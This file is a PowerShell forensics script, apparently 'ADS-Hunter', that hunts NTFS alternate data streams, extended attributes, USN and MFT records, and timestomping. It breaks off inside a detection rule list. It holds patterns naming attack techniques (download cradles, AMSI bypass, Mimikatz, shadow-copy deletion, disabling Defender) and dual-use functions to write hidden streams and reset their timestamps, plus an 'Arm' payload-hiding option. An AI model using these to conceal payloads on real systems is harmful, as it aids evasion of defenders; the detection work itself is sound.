<#
.SYNOPSIS
    ADS-Hunter v5.1 - Maximum Spectrum.
    ADS hunt + EA + VSS + USN Journal + timestomp forensics + steg + Sysmon
    + encrypted/polymorphic arm + web UI + reports + extract + IOC + persist + MFT.

.PARAMETER ExtendedAttrs  Enumerate Extended Attributes (alias: -xattr)
.PARAMETER Vss            Scan Volume Shadow Copies
.PARAMETER Usn            Read USN Journal
.PARAMETER Timeline       USN + timestomp check (implies -Usn)
.PARAMETER Steg          Deep steg analysis
.PARAMETER Sysmon        Sysmon Event 15
.PARAMETER Web           Serve results on http://127.0.0.1:<port>/
.PARAMETER PersistCheck  Detect ADS-referencing persistence
.PARAMETER Mft           Raw MFT parse (Admin)
.PARAMETER Watch         Live monitor (seconds)
.PARAMETER SelfTest      Validation suite
.PARAMETER Extract       Dump streams to folder
.PARAMETER Ioc           Write IOC JSON
.PARAMETER Format        Html|Json|Csv|Misp|All
.PARAMETER Arm           Payload path for -ArmMethod 11-13
.PARAMETER ArmDecoy      Decoy file path
.PARAMETER ArmMethod     11=AES, 12=polymorphic, 13=decoy-swarm
#>
#Requires -Version 5.1

[CmdletBinding()]
param(
    [string[]]$Path,
    [string]$OutHtml,
    [switch]$SelfTest,
    [switch]$NoElevate,
    [switch]$NoOpen,
    [ValidateRange(1,16)][int]$MaxThreads = 8,
    [string]$Arm,
    [ValidateRange(1,13)][int]$ArmMethod = 1,
    [string]$ArmDecoy,
    [string]$ArmKey,
    [int]$DecoyCount = 15,
    [switch]$Mft,
    [string]$Yara,
    [string]$Ioc,
    [ValidateSet('Html','Json','Csv','Misp','All')][string]$Format = 'Html',
    [switch]$PersistCheck,
    [switch]$Deobf,
    [string]$Extract,
    [int]$Watch = 0,
    [Alias('xattr')][switch]$ExtendedAttrs,
    [switch]$Vss,
    [switch]$Usn,
    [switch]$Timeline,
    [switch]$Steg,
    [switch]$Sysmon,
    [switch]$Web,
    [int]$WebPort = 8080,
    [string]$OutDir
)

$script:ToolVersion = '5.1'
$script:OutDir = if ($OutDir) { $OutDir } else {
    $d = [Environment]::GetFolderPath('Desktop')
    if (-not $d -or -not (Test-Path -LiteralPath $d)) { $d = $env:TEMP }
    $d
}

function Write-Info  { Write-Host "[*] $($args[0])" -ForegroundColor Cyan }
function Write-Good  { Write-Host "[+] $($args[0])" -ForegroundColor Green }
function Write-Bad   { Write-Host "[X] $($args[0])" -ForegroundColor Red }
function Write-Warn  { Write-Host "[!] $($args[0])" -ForegroundColor Yellow }

# ===========================================================================
# NATIVE ENGINE
# ===========================================================================
$AdsEngineSource = @'
using System;
using System.Collections.Generic;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Threading;
using Microsoft.Win32.SafeHandles;

public class AdsFinding { public string Path; public string Stream; public long Size; public bool IsDirectory; }

public static class AdsScanner
{
    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    private struct WIN32_FIND_STREAM_DATA
    {
        public long StreamSize;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 296)] public string cStreamName;
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct IO_STATUS_BLOCK { public IntPtr Status; public IntPtr Information; }

    [StructLayout(LayoutKind.Sequential)]
    private struct READ_USN_JOURNAL_DATA
    {
        public long StartUsn;
        public uint ReasonMask;
        public uint ReturnOnlyOnClose;
        public ulong Timeout;
        public ulong BytesToWaitFor;
        public ulong UsnJournalID;
    }

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern IntPtr FindFirstStreamW(string lpFileName, int infoLevel, out WIN32_FIND_STREAM_DATA data, uint dwFlags);
    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern bool FindNextStreamW(IntPtr h, out WIN32_FIND_STREAM_DATA data);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool FindClose(IntPtr h);
    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern SafeFileHandle CreateFileW(string lpFileName, uint dwDesiredAccess, uint dwShareMode,
        IntPtr lpSecurityAttributes, uint dwCreationDisposition, uint dwFlagsAndAttributes, IntPtr hTemplateFile);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool SetFileTime(SafeFileHandle hFile, ref long c, ref long a, ref long w);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool GetFileTime(SafeFileHandle hFile, out long c, out long a, out long w);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool DeviceIoControl(SafeFileHandle h, uint code, IntPtr inBuf, uint inSize,
        byte[] outBuf, uint outSize, out uint ret, IntPtr overlapped);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool DeviceIoControl(SafeFileHandle h, uint code, ref READ_USN_JOURNAL_DATA inBuf, uint inSize,
        byte[] outBuf, uint outSize, out uint ret, IntPtr overlapped);
    [DllImport("ntdll.dll")]
    private static extern int NtQueryEaFile(SafeFileHandle h, out IO_STATUS_BLOCK iosb, byte[] buffer, uint length,
        bool returnSingleEntry, IntPtr eaList, uint eaListLength, IntPtr eaIndex, bool restartScan);

    private static readonly IntPtr INVALID_HANDLE = new IntPtr(-1);

    public static long FilesScanned, DirsScanned, EnumErrors, StreamErrors, SkippedReparse, SkippedCloud, StreamsDropped;
    public static int MaxStreams = 2000000;
    public static volatile string Current = "";
    public static volatile bool Done = true;
    public static volatile bool Cancel;
    public static int LastReadError;

    private static readonly List<AdsFinding> findings = new List<AdsFinding>();
    private static readonly List<string> errorSamples = new List<string>();
    private static readonly Stack<string> dirs = new Stack<string>();
    private static long pending;
    private static int active;

    public static int FindingCount { get { lock (findings) { return findings.Count; } } }
    public static AdsFinding[] GetFindings() { lock (findings) { return findings.ToArray(); } }
    public static string[] GetErrorSamples() { lock (errorSamples) { return errorSamples.ToArray(); } }

    private static void AddSample(string path, string what) { lock (errorSamples) { if (errorSamples.Count < 200) errorSamples.Add(path + " :: " + what); } }

    public static void Start(string[] roots, int threads)
    {
        if (!Done) throw new InvalidOperationException("A scan is already running.");
        FilesScanned = 0; DirsScanned = 0; EnumErrors = 0; StreamErrors = 0; SkippedReparse = 0; SkippedCloud = 0; StreamsDropped = 0; pending = 0;
        Cancel = false; Current = "";
        lock (findings) { findings.Clear(); }
        lock (errorSamples) { errorSamples.Clear(); }
        lock (dirs) { dirs.Clear(); foreach (string r in roots) { pending++; dirs.Push(r); } }
        if (threads < 1) threads = 1;
        active = threads; Done = false;
        for (int i = 0; i < threads; i++)
        {
            try { Thread t = new Thread(Worker); t.IsBackground = true; t.Start(); }
            catch (Exception) { if (Interlocked.Decrement(ref active) == 0) Done = true; }
        }
    }

    private static bool TryPop(out string d) { lock (dirs) { if (dirs.Count > 0) { d = dirs.Pop(); return true; } } d = null; return false; }

    private static void Worker()
    {
        try
        {
            while (!Cancel)
            {
                string d;
                if (TryPop(out d))
                {
                    try { ProcessDir(d); }
                    catch (Exception ex) { Interlocked.Increment(ref EnumErrors); AddSample(d, ex.GetType().Name + ": " + ex.Message); }
                    finally { Interlocked.Decrement(ref pending); }
                }
                else { if (Interlocked.Read(ref pending) == 0) break; Thread.Sleep(2); }
            }
        }
        finally { if (Interlocked.Decrement(ref active) == 0) Done = true; }
    }

    private static void ProcessDir(string dir)
    {
        Current = dir; Interlocked.Increment(ref DirsScanned); CheckPath(dir, true);
        try
        {
            DirectoryInfo di = new DirectoryInfo(ToLong(dir));
            foreach (FileSystemInfo fsi in di.EnumerateFileSystemInfos())
            {
                if (Cancel) return;
                FileAttributes a = fsi.Attributes;
                if ((a & FileAttributes.ReparsePoint) != 0) { Interlocked.Increment(ref SkippedReparse); continue; }
                string full = System.IO.Path.Combine(dir, fsi.Name);
                if ((a & FileAttributes.Directory) != 0) { lock (dirs) { Interlocked.Increment(ref pending); dirs.Push(full); } }
                else
                {
                    if ((a & (FileAttributes)(0x1000 | 0x40000 | 0x400000)) != 0) { Interlocked.Increment(ref SkippedCloud); continue; }
                    Interlocked.Increment(ref FilesScanned); CheckPath(full, false);
                }
            }
        }
        catch (Exception ex) { Interlocked.Increment(ref EnumErrors); AddSample(dir, ex.GetType().Name + ": " + ex.Message); }
    }

    private static string ToLong(string p)
    {
        if (p.StartsWith(@"\\?\", StringComparison.Ordinal)) return p;
        if (p.StartsWith(@"\\", StringComparison.Ordinal)) return @"\\?\UNC\" + p.Substring(2);
        return @"\\?\" + p;
    }

    private static void CheckPath(string path, bool isDir)
    {
        WIN32_FIND_STREAM_DATA data;
        IntPtr h = FindFirstStreamW(ToLong(path), 0, out data, 0);
        if (h == INVALID_HANDLE)
        {
            int err = Marshal.GetLastWin32Error();
            if (err != 38 && err != 1) { Interlocked.Increment(ref StreamErrors); AddSample(path, "FindFirstStreamW err " + err); }
            return;
        }
        try
        {
            do
            {
                string n = data.cStreamName;
                if (n == null || n.Length <= 7) continue;
                if (!n.EndsWith(":$DATA", StringComparison.Ordinal)) continue;
                lock (findings)
                {
                    if (findings.Count >= MaxStreams) { Interlocked.Increment(ref StreamsDropped); continue; }
                    AdsFinding f = new AdsFinding(); f.Path = path; f.Stream = n.Substring(1, n.Length - 7); f.Size = data.StreamSize; f.IsDirectory = isDir;
                    findings.Add(f);
                }
            } while (FindNextStreamW(h, out data));
            int e2 = Marshal.GetLastWin32Error();
            if (e2 != 38 && e2 != 0) { Interlocked.Increment(ref StreamErrors); AddSample(path, "FindNextStreamW err " + e2); }
        }
        finally { FindClose(h); }
    }

    private static FileStream OpenStream(string path, string stream, bool write)
    {
        string full = ToLong(path) + ":" + stream;
        uint access = write ? 0x40000000u : 0x80000000u;
        uint disp = write ? 2u : 3u;
        SafeFileHandle h = CreateFileW(full, access, 7u, IntPtr.Zero, disp, 0x02000000u | 0x00200000u, IntPtr.Zero);
        if (h.IsInvalid) { int err = Marshal.GetLastWin32Error(); LastReadError = err; throw new IOException("Cannot open stream (err " + err + ")"); }
        return new FileStream(h, write ? FileAccess.Write : FileAccess.Read, 4096, false);
    }

    public static byte[] ReadHead(string path, string stream, int max)
    {
        LastReadError = 0;
        try
        {
            using (FileStream fs = OpenStream(path, stream, false))
            {
                byte[] buf = new byte[max]; int total = 0;
                while (total < max) { int n = fs.Read(buf, total, max - total); if (n <= 0) break; total += n; }
                byte[] res = new byte[total]; Array.Copy(buf, res, total); return res;
            }
        }
        catch (Exception) { if (LastReadError == 0) LastReadError = -1; return null; }
    }

    public static string HashStream(string path, string stream)
    {
        try { using (FileStream fs = OpenStream(path, stream, false)) using (SHA256 sha = SHA256.Create()) return BitConverter.ToString(sha.ComputeHash(fs)).Replace("-", "").ToLowerInvariant(); }
        catch (Exception) { return ""; }
    }

    public static void WriteStream(string path, string stream, byte[] data)
    {
        using (FileStream fs = OpenStream(path, stream, true)) fs.Write(data, 0, data.Length);
    }

    public static double Entropy(byte[] data)
    {
        if (data == null || data.Length == 0) return 0.0;
        int[] c = new int[256]; for (int i = 0; i < data.Length; i++) c[data[i]]++;
        double e = 0.0, n = data.Length;
        for (int i = 0; i < 256; i++) { if (c[i] == 0) continue; double p = c[i] / n; e -= p * Math.Log(p, 2.0); }
        return e;
    }

    public static double PrintableRatio(byte[] data)
    {
        if (data == null || data.Length == 0) return 0.0;
        int ok = 0; for (int i = 0; i < data.Length; i++) { byte b = data[i]; if (b == 9 || b == 10 || b == 13 || (b >= 32 && b < 127)) ok++; }
        return (double)ok / data.Length;
    }

    public static bool LooksUtf16(byte[] d)
    {
        if (d == null || d.Length < 8) return false;
        int pairs = d.Length / 2, z = 0; for (int i = 1; i < d.Length; i += 2) if (d[i] == 0) z++;
        return z * 10 >= pairs * 7;
    }

    public static bool SetStreamTimes(string path, string stream, DateTime t)
    {
        try
        {
            string full = ToLong(path) + ":" + stream;
            SafeFileHandle h = CreateFileW(full, 0x100u, 7u, IntPtr.Zero, 3u, 0x02000000u, IntPtr.Zero);
            if (h.IsInvalid) return false;
            long ft = t.ToFileTimeUtc(); bool ok = SetFileTime(h, ref ft, ref ft, ref ft); h.Close(); return ok;
        }
        catch (Exception) { return false; }
    }

    public static bool GetStreamTimes(string path, string stream, out long c, out long a, out long w)
    {
        c = a = w = 0;
        try
        {
            string full = ToLong(path) + ":" + stream;
            SafeFileHandle h = CreateFileW(full, 0x80u, 7u, IntPtr.Zero, 3u, 0x02000000u, IntPtr.Zero);
            if (h.IsInvalid) return false;
            bool ok = GetFileTime(h, out c, out a, out w); h.Close(); return ok;
        }
        catch (Exception) { return false; }
    }

    public static string[] ReadExtendedAttributes(string path)
    {
        var result = new List<string>();
        SafeFileHandle h = CreateFileW(ToLong(path), 0x80000000u | 0x0008u, 7u, IntPtr.Zero, 3u, 0x02000000u, IntPtr.Zero);
        if (h.IsInvalid) return result.ToArray();
        try
        {
            byte[] buf = new byte[65536];
            IO_STATUS_BLOCK iosb;
            int st = NtQueryEaFile(h, out iosb, buf, (uint)buf.Length, false, IntPtr.Zero, 0, IntPtr.Zero, true);
            if (st < 0) return result.ToArray();
            int offset = 0;
            while (offset + 8 <= buf.Length)
            {
                int nextOff = BitConverter.ToInt32(buf, offset);
                byte flags = buf[offset + 4];
                byte nameLen = buf[offset + 5];
                int valueLen = BitConverter.ToUInt16(buf, offset + 6);
                if (nameLen == 0) break;
                string name = Encoding.ASCII.GetString(buf, offset + 8, nameLen);
                int valOff = offset + 8 + nameLen;
                if (valOff + valueLen > buf.Length) break;
                byte[] val = new byte[valueLen];
                Array.Copy(buf, valOff, val, 0, valueLen);
                string hex = BitConverter.ToString(val).Replace("-", "");
                result.Add(name + "|" + valueLen + "|" + hex);
                if (nextOff <= 0) break;
                offset += nextOff;
                if (offset >= buf.Length) break;
            }
        }
        catch (Exception) { }
        finally { h.Close(); }
        return result.ToArray();
    }

    public static string[] ReadUsnJournal(string driveLetter, int maxRecords, int sinceHours)
    {
        var result = new List<string>();
        string vol = @"\\.\" + driveLetter.TrimEnd('\\');
        SafeFileHandle h = CreateFileW(vol, 0x80000000u, 3u, IntPtr.Zero, 3u, 0, IntPtr.Zero);
        if (h.IsInvalid) return result.ToArray();
        try
        {
            byte[] jd = new byte[56];
            uint ret;
            IntPtr jdIn = Marshal.AllocHGlobal(4);
            Marshal.WriteInt32(jdIn, 0);
            bool q = DeviceIoControl(h, 0x000900F4u, jdIn, 0, jd, (uint)jd.Length, out ret, IntPtr.Zero);
            Marshal.FreeHGlobal(jdIn);
            if (!q) return result.ToArray();
            ulong journalId = BitConverter.ToUInt64(jd, 0);
            long firstUsn = BitConverter.ToInt64(jd, 8);
            long nextUsn = BitConverter.ToInt64(jd, 16);

            READ_USN_JOURNAL_DATA rdata = new READ_USN_JOURNAL_DATA();
            rdata.StartUsn = firstUsn;
            rdata.ReasonMask = 0xFFFFFFFFu;
            rdata.ReturnOnlyOnClose = 0;
            rdata.Timeout = 0;
            rdata.BytesToWaitFor = 0;
            rdata.UsnJournalID = journalId;

            int bufSize = 262144;
            byte[] buf = new byte[bufSize];
            DateTime cutoff = DateTime.UtcNow.AddHours(-sinceHours);
            long cutoffFt = cutoff.ToFileTimeUtc();

            int total = 0;
            while (total < maxRecords)
            {
                uint bytesReturned;
                bool r = DeviceIoControl(h, 0x000900BBu, ref rdata, (uint)Marshal.SizeOf(typeof(READ_USN_JOURNAL_DATA)), buf, (uint)bufSize, out bytesReturned, IntPtr.Zero);
                if (!r || bytesReturned < 8) break;
                long nextStart = BitConverter.ToInt64(buf, 0);
                int p = 8;
                while (p + 60 <= bytesReturned)
                {
                    int recLen = BitConverter.ToInt32(buf, p);
                    if (recLen < 60 || p + recLen > bytesReturned) break;
                    long usn = BitConverter.ToInt64(buf, p + 24);
                    long ft = BitConverter.ToInt64(buf, p + 32);
                    uint reason = BitConverter.ToUInt32(buf, p + 40);
                    uint fileAttr = BitConverter.ToUInt32(buf, p + 52);
                    int nameLen = BitConverter.ToUInt16(buf, p + 56);
                    int nameOff = BitConverter.ToUInt16(buf, p + 58);
                    if (nameOff + nameLen <= recLen && nameOff + nameLen <= buf.Length - p)
                    {
                        string fn = Encoding.Unicode.GetString(buf, p + nameOff, nameLen);
                        if (ft >= cutoffFt)
                        {
                            result.Add(ft + "|" + reason + "|" + fileAttr + "|" + fn + "|" + usn);
                            total++;
                            if (total >= maxRecords) break;
                        }
                    }
                    p += recLen;
                }
                if (nextStart == 0 || nextStart <= rdata.StartUsn) break;
                rdata.StartUsn = nextStart;
            }
        }
        catch (Exception) { }
        finally { h.Close(); }
        return result.ToArray();
    }

    public static string[] ReadMftTimestamps(string driveLetter, int maxRecords)
    {
        var result = new List<string>();
        string vol = @"\\.\" + driveLetter.TrimEnd('\\');
        SafeFileHandle h = CreateFileW(vol, 0x80000000u, 3u, IntPtr.Zero, 3u, 0, IntPtr.Zero);
        if (h.IsInvalid) return result.ToArray();
        try
        {
            byte[] boot = new byte[512];
            using (var fs = new FileStream(h, FileAccess.Read, 4096, false))
            {
                fs.Read(boot, 0, 512);
                int bps = BitConverter.ToUInt16(boot, 0x0B);
                int spc = boot[0x0D];
                long mftLcn = BitConverter.ToInt64(boot, 0x30);
                long mftSize = BitConverter.ToInt64(boot, 0x28);
                int clusterSize = bps * spc;
                long mftOffset = mftLcn * clusterSize;
                if (mftSize <= 0 || mftSize > 2L * 1024 * 1024 * 1024) mftSize = 64L * 1024 * 1024;
                int recSize = 1024;
                if (boot.Length > 0x40) { int r = BitConverter.ToInt32(boot, 0x40); if (r < 0) recSize = 1 << (-r); }
                long totalRecs = mftSize / recSize;
                if (totalRecs > maxRecords) totalRecs = maxRecords;
                byte[] rec = new byte[recSize];
                fs.Seek(mftOffset, SeekOrigin.Begin);
                for (long i = 0; i < totalRecs; i++)
                {
                    int n = fs.Read(rec, 0, recSize);
                    if (n < recSize) break;
                    if (rec[0] != 'F' || rec[1] != 'I' || rec[2] != 'L' || rec[3] != 'E') continue;
                    int attrOff = BitConverter.ToUInt16(rec, 0x14);
                    int usedSize = BitConverter.ToInt32(rec, 0x18);
                    if (attrOff <= 0 || attrOff >= usedSize) continue;
                    int p = attrOff;
                    long siCr = 0, siMw = 0, siAc = 0, fnCr = 0, fnMw = 0, fnAc = 0;
                    bool hasSi = false, hasFn = false;
                    string fnName = "";
                    while (p + 4 <= usedSize && p + 4 <= rec.Length)
                    {
                        int type = BitConverter.ToInt32(rec, p);
                        if (type == -1 || type == 0) break;
                        int len = BitConverter.ToInt32(rec, p + 4);
                        if (len < 16 || p + len > rec.Length) break;
                        if (type == 0x10 && len >= 0x48)
                        {
                            siCr = BitConverter.ToInt64(rec, p + 0x10);
                            siMw = BitConverter.ToInt64(rec, p + 0x18);
                            siAc = BitConverter.ToInt64(rec, p + 0x20);
                            hasSi = true;
                        }
                        else if (type == 0x30 && len >= 0x68)
                        {
                            fnCr = BitConverter.ToInt64(rec, p + 0x10);
                            fnMw = BitConverter.ToInt64(rec, p + 0x18);
                            fnAc = BitConverter.ToInt64(rec, p + 0x20);
                            int nameLen = rec[p + 0x40];
                            int nameOff = BitConverter.ToUInt16(rec, p + 0x42);
                            if (nameLen > 0 && nameOff + nameLen * 2 <= len)
                                fnName = Encoding.Unicode.GetString(rec, p + nameOff, nameLen * 2);
                            hasFn = true;
                        }
                        p += len;
                    }
                    if (hasSi && hasFn)
                    {
                        bool stomped = false;
                        if (siMw > 0 && fnMw > 0)
                        {
                            long diff = fnMw - siMw;
                            if (Math.Abs(diff) > TimeSpan.TicksPerDay * 2) stomped = true;
                        }
                        if (stomped)
                            result.Add("mft:" + i + "|" + fnName + "|" + siMw + "|" + fnMw + "|" + Math.Abs(fnMw - siMw) / TimeSpan.TicksPerHour);
                    }
                }
            }
        }
        catch (Exception) { }
        finally { h.Close(); }
        return result.ToArray();
    }
}
'@

$AdsMftSource = @'
using System;
using System.Collections.Generic;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using Microsoft.Win32.SafeHandles;

public static class AdsMftV5
{
    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern SafeFileHandle CreateFileW(string lpFileName, uint dwDesiredAccess, uint dwShareMode,
        IntPtr lpSecurityAttributes, uint dwCreationDisposition, uint dwFlagsAndAttributes, IntPtr hTemplateFile);

    public static string[] EnumerateStreams(string driveLetter)
    {
        var result = new List<string>();
        string vol = @"\\.\" + driveLetter.TrimEnd('\\');
        SafeFileHandle h = CreateFileW(vol, 0x80000000u, 3u, IntPtr.Zero, 3u, 0, IntPtr.Zero);
        if (h.IsInvalid) throw new IOException("Cannot open volume " + vol + " err=" + Marshal.GetLastWin32Error());
        try
        {
            byte[] boot = new byte[512];
            using (var fs = new FileStream(h, FileAccess.Read, 4096, false))
            {
                fs.Read(boot, 0, 512);
                if (boot[3] != 0x4E || boot[4] != 0x54 || boot[5] != 0x46 || boot[6] != 0x53)
                    throw new IOException("not NTFS");
                int bps = BitConverter.ToUInt16(boot, 0x0B);
                int spc = boot[0x0D];
                long mftLcn = BitConverter.ToInt64(boot, 0x30);
                long mftSize = BitConverter.ToInt64(boot, 0x28);
                int clusterSize = bps * spc;
                long mftOffset = mftLcn * clusterSize;
                if (mftSize <= 0 || mftSize > 2L * 1024 * 1024 * 1024) mftSize = 64L * 1024 * 1024;
                int recSize = 1024;
                if (boot.Length > 0x40) { int r = BitConverter.ToInt32(boot, 0x40); if (r < 0) recSize = 1 << (-r); }
                long totalRecs = mftSize / recSize;
                if (totalRecs > 5000000) totalRecs = 5000000;
                byte[] rec = new byte[recSize];
                fs.Seek(mftOffset, SeekOrigin.Begin);
                for (long i = 0; i < totalRecs; i++)
                {
                    int n = fs.Read(rec, 0, recSize);
                    if (n < recSize) break;
                    if (rec[0] != 'F' || rec[1] != 'I' || rec[2] != 'L' || rec[3] != 'E') continue;
                    int attrOff = BitConverter.ToUInt16(rec, 0x14);
                    int usedSize = BitConverter.ToInt32(rec, 0x18);
                    if (attrOff <= 0 || attrOff >= usedSize) continue;
                    int p = attrOff;
                    while (p + 4 <= usedSize && p + 4 <= rec.Length)
                    {
                        int type = BitConverter.ToInt32(rec, p);
                        if (type == -1 || type == 0) break;
                        int len = BitConverter.ToInt32(rec, p + 4);
                        if (len < 16 || p + len > rec.Length) break;
                        if (type == 0x80)
                        {
                            int nameLen = rec[p + 9];
                            int nameOff = BitConverter.ToUInt16(rec, p + 10);
                            bool nonResident = rec[p + 8] == 1;
                            long realSize = nonResident
                                ? BitConverter.ToInt64(rec, p + 0x30)
                                : BitConverter.ToUInt32(rec, p + 0x10);
                            string nm = "";
                            if (nameLen > 0 && nameOff + nameLen * 2 <= len)
                                nm = Encoding.Unicode.GetString(rec, p + nameOff, nameLen * 2);
                            if (!string.IsNullOrEmpty(nm))
                                result.Add("mft:" + i + "|" + nm + "|" + realSize);
                        }
                        p += len;
                    }
                }
            }
        }
        finally { h.Close(); }
        return result.ToArray();
    }
}
'@

# ===========================================================================
# KNOWLEDGE BASE
# ===========================================================================
$script:KnownStreams = @(
    @{ Pattern = 'Zone.Identifier';     Max = 4096 },
    @{ Pattern = 'SmartScreen';         Max = 1024 },
    @{ Pattern = '$CI.CATALOGHINT';     Max = 16384 },
    @{ Pattern = '$KERNEL.PURGE.*';     Max = 16384 },
    @{ Pattern = 'encryptable';         Max = 1024 },
    @{ Pattern = 'OECustomProperty';    Max = 16384 },
    @{ Pattern = 'favicon';             Max = 65536 },
    @{ Pattern = 'AFP_AfpInfo';         Max = 1024 },
    @{ Pattern = 'AFP_Resource';        Max = 5242880 },
    @{ Pattern = 'com.dropbox.attrs';   Max = 8192 },
    @{ Pattern = 'com.apple.*';         Max = 16384 },
    @{ Pattern = '*SummaryInformation'; Max = 131072 }
)

$script:Signatures = @(
    @{ Magic = [byte[]](0x7F,0x45,0x4C,0x46); Name = 'ELF executable'; Weight = 40 },
    @{ Magic = [byte[]](0x4C,0x00,0x00,0x00,0x01,0x14,0x02,0x00); Name = 'Windows shortcut (.lnk)'; Weight = 35 },
    @{ Magic = [byte[]](0xCA,0xFE,0xBA,0xBE); Name = 'Java class / Mach-O universal'; Weight = 30 },
    @{ Magic = [byte[]](0x50,0x4B,0x03,0x04); Name = 'ZIP archive'; Weight = 25 },
    @{ Magic = [byte[]](0x37,0x7A,0xBC,0xAF,0x27,0x1C); Name = '7-Zip archive'; Weight = 25 },
    @{ Magic = [byte[]](0x52,0x61,0x72,0x21); Name = 'RAR archive'; Weight = 25 },
    @{ Magic = [byte[]](0x4D,0x53,0x43,0x46); Name = 'Cabinet (CAB)'; Weight = 25 },
    @{ Magic = [byte[]](0xD0,0xCF,0x11,0xE0,0xA1,0xB1,0x1A,0xE1); Name = 'OLE2 document'; Weight = 25 },
    @{ Magic = [byte[]](0x23,0x21); Name = 'script with #! header'; Weight = 20 },
    @{ Magic = [byte[]](0x1F,0x8B); Name = 'gzip archive'; Weight = 15 },
    @{ Magic = [byte[]](0x25,0x50,0x44,0x46); Name = 'PDF document'; Weight = 15 }
)

$script:StrongPattern = '(?i)(FromBase64String|Invoke-Expression|\biex\b|DownloadString|DownloadFile|Net\.WebClient|Invoke-WebRequest|-enc(odedcommand)?\s|\[Reflection\.Assembly\]|VirtualAlloc|CreateRemoteThread|WScript\.Shell)'
$script:WeakPattern = '(?i)(powershell|pwsh|cmd\.exe|cmd\s+/c|wscript|cscript|mshta|rundll32|regsvr32|certutil|bitsadmin|schtasks|msiexec|<script|eval\(|CreateObject|LoadLibrary)'
$script:UrlPattern = '(?i)(https?|ftp)://'
$script:ExeNamePattern = '(?i)\.(exe|dll|sys|scr|com|bat|cmd|ps1|psm1|vbs|vbe|js|jse|wsf|wsh|hta|lnk|msi|jar|cpl|pif)$'
$script:RiskyFolderPattern = '(?i)\\(Startup|Temp|AppData\\Roaming|ProgramData|Users\\Public|Downloads)\\'
$script:SpoofPattern = '[\u202A-\u202E\u2066-\u2069\u200E\u200F\u061C]'
$script:SevRank = @{ CRITICAL = 5; HIGH = 4; MEDIUM = 3; LOW = 2; INFO = 1 }

$script:YaraRules = @(
    @{ Name = 'PS_EncodedCommand'; Meta = 'PowerShell -enc base64'; Strings = @('(?i)-e(nc|ncodedcommand)?\s+[A-Za-z0-9+/=]{20,}'); Condition = 'all' },
    @{ Name = 'CS_Beacon_Strings'; Meta = 'Cobalt Strike markers'; Strings = @('(?i)ReflectiveLoader','(?i)%%MAGIC%%','(?i)Bearer ','(?i) /submit\.php'); Condition = '2 of' },
    @{ Name = 'Mimikatz_Strings'; Meta = 'Mimikatz cluster'; Strings = @('(?i)sekurlsa::','(?i)lsadump::','(?i)kerberos::golden','(?i)mimikatz'); Condition = '2 of' },
    @{ Name = 'Meterpreter_Strings'; Meta = 'Meterpreter markers'; Strings = @('(?i)metsrv','(?i)stdapi_','(?i)ReflectiveLoader'); Condition = '2 of' },
    @{ Name = 'PS_Download_Cradle'; Meta = 'Classic download cradle'; Strings = @('(?i)DownloadString','(?i)DownloadFile','(?i)iex\b','(?i)Invoke-Expression'); Condition = '2 of' },
    @{ Name = 'PS_AMSI_Bypass'; Meta = 'AMSI/ETW patch'; Strings = @('(?i)amsiutils','(?i)AmsiScanBuffer','(?i)VirtualProtect','(?i)EtwEventWrite'); Condition = '2 of' },
    @{ Name = 'Shellcode_Heap'; Meta = 'Shellcode-style heap alloc'; Strings = @('(?i)VirtualAlloc','(?i)WriteProcessMemory','(?i)CreateRemoteThread'); Condition = 'all' },
    @{ Name = 'WMI_Persistence'; Meta = 'WMI permanent subscription'; Strings = @('(?i)__EventFilter','(?i)CommandLineEventConsumer','(?i)__FilterToConsumerBinding'); Condition = '2 of' },
    @{ Name = 'B64_Payload'; Meta = 'Long base64 blob'; Strings = @('(?i)[A-Za-z0-9+/]{200,}={0,2}'); Condition = 'all' },
    @{ Name = 'PS_Reflection_Load'; Meta = 'Assembly reflection load'; Strings = @('(?i)Reflection\.Assembly','(?i)LoadWithPartialName','(?i)LoadFrom'); Condition = '2 of' },
    @{ Name = 'Psexec_Copy'; Meta = 'Admin share copy'; Strings = @('(?i)ADMIN\$','(?i)System32\\\\?.*\.exe'); Condition = '2 of' },
    @{ Name = 'Hex_Encoded_PE'; Meta = 'Hex-encoded MZ'; Strings = @('(?i)4D5A9000'); Condition = 'all' },
    @{ Name = 'Tor_Onion'; Meta = '.onion address'; Strings = @('(?i)[a-z2-7]{16,56}\.onion'); Condition = 'all' },
    @{ Name = 'LOLBIN_Chain'; Meta = 'LOLBin chain'; Strings = @('(?i)(mshta|rundll32|regsvr32|certutil|bitsadmin)','(?i)(http|\\\\|/)'); Condition = 'all' },
    @{ Name = 'Keylog_API'; Meta = 'Keystroke log APIs'; Strings = @('(?i)GetAsyncKeyState','(?i)GetKeyState','(?i)SetWindowsHookEx'); Condition = '2 of' },
    @{ Name = 'Clipboard_Hijack'; Meta = 'Wallet swapper'; Strings = @('(?i)(SetClipboardData|GetClipboardData)','(?i)(bc1|0x)[a-f0-9]{25,}'); Condition = 'all' },
    @{ Name = 'WScript_Host'; Meta = 'WScript.Shell'; Strings = @('(?i)WScript\.Shell'); Condition = 'all' },
    @{ Name = 'PE_Header'; Meta = 'MZ + PE marker'; Strings = @('(?s)^MZ.{0,64}PE\x00\x00'); Condition = 'all' },
    @{ Name = 'AutoRun_Reg'; Meta = 'Autorun registry'; Strings = @('(?i)CurrentVersion\\\\Run','(?i)CurrentVersion\\\\RunOnce'); Condition = 'all' },
    @{ Name = 'Shadow_Copy_Del'; Meta = 'Anti-forensic shadow delete'; Strings = @('(?i)vssadmin.*delete','(?i)wmic\s+shadowcopy'); Condition = 'all' },
    @{ Name = 'Disable_Defender'; Meta = 'Defender disable'; Strings = @('(?i)Set-MpPreference','(?i)DisableRealtimeMonitoring','(?i)Add-MpPreference.*Exclusion'); Condition = 'any' },
